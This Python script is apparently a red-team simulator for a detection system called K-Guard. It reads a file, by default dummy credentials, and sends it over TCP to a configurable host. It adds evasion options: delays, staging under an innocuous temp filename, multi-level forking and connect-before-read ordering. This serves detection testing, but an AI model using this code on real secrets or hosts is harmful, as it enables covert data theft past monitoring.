#!/usr/bin/env python3
"""
K-Guard Adaptive Exfiltration Attack Simulator

Gadgets compose freely, e.g.:
  python3 script/adaptive_exfil.py --ip 10.0.0.5 --port 443 --delay 6 --stage --split-depth 2
  python3 script/adaptive_exfil.py --connect-first --port 4444

Gadget list:
  --delay N          timing gadget: wait N seconds between read and connect (default 0.5)
  --stage            path-obfuscation gadget: copy the secret to an innocuous filename first
  --split-depth N    process-split gadget: fork N levels deep before connecting.
                      1 = connecting process is a direct child of the reader (old --split).
                      2 = connecting process is a grandchild of the reader.
                      0 (default) = no fork; same process does both halves.
  --connect-first    ordering gadget: open and hold the TCP connection BEFORE reading the
                      file, then read, then send over the already-open socket. This flips
                      the normal read-then-connect order used everywhere else in this script.
"""

import argparse
import os
import shutil
import socket
import sys
import tempfile
import time

from exfil import setup_dummy_file  # reuse the existing dummy-credentials helper


def _read_payload(filepath):
    with open(filepath, "r") as f:
        return f.read()


def _send_over_socket(sock, payload, label):
    sock.sendall(f"EXFILTRATED DATA:\n{payload}\n".encode("utf-8"))
    print(f"[+] [{label}] Exfiltration complete.")


def _send_file(filepath, target_ip, target_port, label):
    """Reads filepath and sends its contents to target_ip:target_port. Runs in whichever
    process (parent or forked descendant) is responsible for the network leg.
    This is the normal read-then-connect order; see _send_file_connect_first for the
    flipped ordering gadget."""
    print(f"[*] [{label}] Opening {filepath} for transmission (PID: {os.getpid()})...")
    payload = _read_payload(filepath)
    print(f"[+] [{label}] Read {len(payload)} bytes.")

    print(f"[*] [{label}] Connecting to {target_ip}:{target_port}...")
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(5.0)
            s.connect((target_ip, target_port))
            _send_over_socket(s, payload, label)
    except ConnectionRefusedError:
        print(f"[-] [{label}] Connection refused! Start a listener first (e.g. `nc -lvnp {target_port}`).")
    except Exception as e:
        print(f"[-] [{label}] Network error occurred: {e}")


def _send_file_connect_first(filepath, target_ip, target_port, label):
    """Ordering gadget: open and HOLD the TCP connection first, then read the sensitive
    file, then send. The connect() syscall happens before the openat() of the secret,
    the reverse of _send_file's order. Tests whether a detection rule assumes
    read-then-connect ordering."""
    print(f"[*] [{label}] Connecting to {target_ip}:{target_port} BEFORE reading anything (PID: {os.getpid()})...")
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5.0)
        s.connect((target_ip, target_port))
    except ConnectionRefusedError:
        print(f"[-] [{label}] Connection refused! Start a listener first (e.g. `nc -lvnp {target_port}`).")
        return
    except Exception as e:
        print(f"[-] [{label}] Network error occurred while connecting: {e}")
        return

    with s:
        print(f"[*] [{label}] Connection held open. Now opening {filepath}...")
        try:
            payload = _read_payload(filepath)
        except Exception as e:
            print(f"[-] [{label}] Failed to read file: {e}")
            return
        print(f"[+] [{label}] Read {len(payload)} bytes.")
        try:
            _send_over_socket(s, payload, label)
        except Exception as e:
            print(f"[-] [{label}] Network error occurred while sending: {e}")


def _fork_chain(depth, final_action):
    """Forks `depth` times, each descendant waiting on the next, so that only the
    deepest descendant runs final_action(). depth=1 -> a direct child runs it.
    depth=2 -> a grandchild runs it. depth=0 -> final_action() runs in this process.
    Returns True if this process already ran final_action() (i.e. is the leaf or
    depth was 0) and the caller should stop, False if this process is an ancestor
    that has finished waiting for its descendant and should also stop (it already
    did its job by waiting)."""
    if depth <= 0:
        final_action()
        return

    pid = os.fork()
    if pid == 0:
        # Child: either recurse one level deeper, or (at depth 1) do the real work.
        if depth == 1:
            final_action()
        else:
            _fork_chain(depth - 1, final_action)
        os._exit(0)
    else:
        os.waitpid(pid, 0)


def run_adaptive_exfiltration(target_ip, target_port, file_to_steal, delay, stage,
                               split_depth, connect_first):
    print(f"[*] Starting Adaptive Exfiltration Simulation (PID: {os.getpid()})")
    print(f"[*] Gadgets: delay={delay}s port={target_port} stage={stage} "
          f"split_depth={split_depth} connect_first={connect_first}")

    read_path = file_to_steal
    staged = False

    if connect_first:
        # Ordering gadget takes priority over the plain read-first path below;
        # it does its own open() internally, after connecting.
        send_fn = lambda path, label: _send_file_connect_first(path, target_ip, target_port, label)
    else:
        send_fn = lambda path, label: _send_file(path, target_ip, target_port, label)

    if stage:
        # path-obfuscation gadget: copy to an innocuous name. For connect-first this
        # still happens up front, since staging is a file-system gadget independent
        # of connection ordering.
        fd, staged_path = tempfile.mkstemp(prefix=".cache_", suffix=".dat")
        os.close(fd)
        shutil.copyfile(file_to_steal, staged_path)
        print(f"[*] [stage] Staged a copy of {file_to_steal} at {staged_path}")
        read_path = staged_path
        staged = True
    elif not connect_first:
        # Plain read-first path with no staging: do a throwaway read now so the
        # OPENS edge timestamp for a non-split run matches the original script's
        # behavior. (connect-first always reads inside send_fn, after connecting.)
        print(f"[*] Attempting to read: {file_to_steal}")
        with open(file_to_steal, "r") as f:
            f.read()
        print("[+] Read succeeded.")

    def do_network_leg(label):
        time.sleep(delay)
        send_fn(read_path, label)

    if split_depth > 0:
        _fork_chain(split_depth, lambda: do_network_leg("descendant"))
        if staged:
            os.remove(read_path)
        print(f"[+] Parent: descendant exfil process (depth={split_depth}) finished.")
        return

    # Not split: same process does both halves.
    do_network_leg("main")
    if staged:
        os.remove(read_path)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        description="K-Guard Adaptive Exfiltration Attack Simulator",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument("--ip", default="127.0.0.1", help="Destination IP (default: 127.0.0.1)")
    parser.add_argument("--port", type=int, default=9999, help="Destination Port (default: 9999)")
    parser.add_argument("--file", default="/tmp/kguard_dummy_credentials.txt", help="Path to file to read")
    parser.add_argument("--delay", type=float, default=0.5,
                         help="Seconds between read and connect (timing gadget; default: 0.5)")
    parser.add_argument("--stage", action="store_true",
                         help="Path-obfuscation gadget: copy to an innocuous filename first")
    parser.add_argument("--split-depth", type=int, default=0,
                         help="Process-split gadget: fork this many levels before connecting. "
                              "1 = direct child connects (old --split). 2 = grandchild connects. "
                              "0 = no fork (default).")
    parser.add_argument("--split", action="store_true",
                         help="Deprecated alias for --split-depth 1, kept for backward compatibility.")
    parser.add_argument("--connect-first", action="store_true",
                         help="Ordering gadget: connect before reading the file, instead of after.")

    args = parser.parse_args()

    split_depth = args.split_depth
    if args.split and split_depth == 0:
        split_depth = 1

    if not hasattr(os, "fork") and split_depth > 0:
        print("[-] --split-depth requires os.fork(), which isn't available on this platform.")
        sys.exit(1)

    if args.file == "/tmp/kguard_dummy_credentials.txt":
        setup_dummy_file(args.file)

    run_adaptive_exfiltration(args.ip, args.port, args.file, args.delay, args.stage,
                               split_depth, args.connect_first)
